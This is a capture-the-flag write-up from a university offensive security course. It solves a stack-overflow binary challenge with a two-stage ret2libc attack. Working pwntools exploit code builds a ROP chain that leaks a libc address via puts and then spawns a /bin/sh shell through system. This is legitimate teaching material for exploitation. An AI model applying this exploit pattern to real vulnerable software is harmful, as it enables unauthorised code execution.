# Dusty Scrolls

**Category:** pwn / classic 2-stage ret2libc · **Course:** Offensive Security (PoliTo)

## Challenge

The textbook ret2libc setup: a plain stack overflow, no format-string helper, and the target `libc` provided alongside the binary so its symbol offsets are known.

## Vulnerability

64-byte buffer, unbounded-enough `read(..., 256)`, no canary, and no leak primitive baked into the prompt — the leak has to be built manually using the binary's own machinery (`puts@plt`).

## Exploitation

**Stage 1 — leak:** ROP into `puts(puts@got)` and return to `main` for a second shot at the bug, which prints `puts`'s real runtime address straight from libc's GOT entry.

```python
offset_rip = 72
rdi        = elf.sym.pop_rdi_ret

payload = flat(
    b"A" * offset_rip,
    p64(rdi),
    p64(elf.got['puts']),
    p64(elf.plt['puts']),
    p64(elf.sym['main']),        # return to main for a second overflow
)
```

Resolve the libc base from the leak:

```python
leak_puts    = u64(p.recvline().strip().ljust(8, b'\x00'))
libc.address = leak_puts - libc.sym['puts']
```

**Stage 2 — pwn:** with the libc base known, ROP into `system("/bin/sh")` using `system`'s offset and a `/bin/sh` string found inside libc itself.

```python
ret    = 0x000000000040101a          # bare `ret`, for 16-byte stack alignment
binish = next(libc.search(b"/bin/sh\x00"))
system = libc.sym['system']

payload = flat(
    b"A" * offset_rip,
    p64(ret),
    p64(rdi),
    p64(binish),
    p64(system),
)
```

## Files

- `main.c` — challenge source
- `ret2libc_leak` — compiled challenge binary
- `libc.so.6` — target libc (needed so the exploit's offsets match)
- `solve.py` — working exploit (pwntools)

## Flag

`offsec{...redacted...}` — captured against the remote instance; redacted here per standard write-up etiquette.
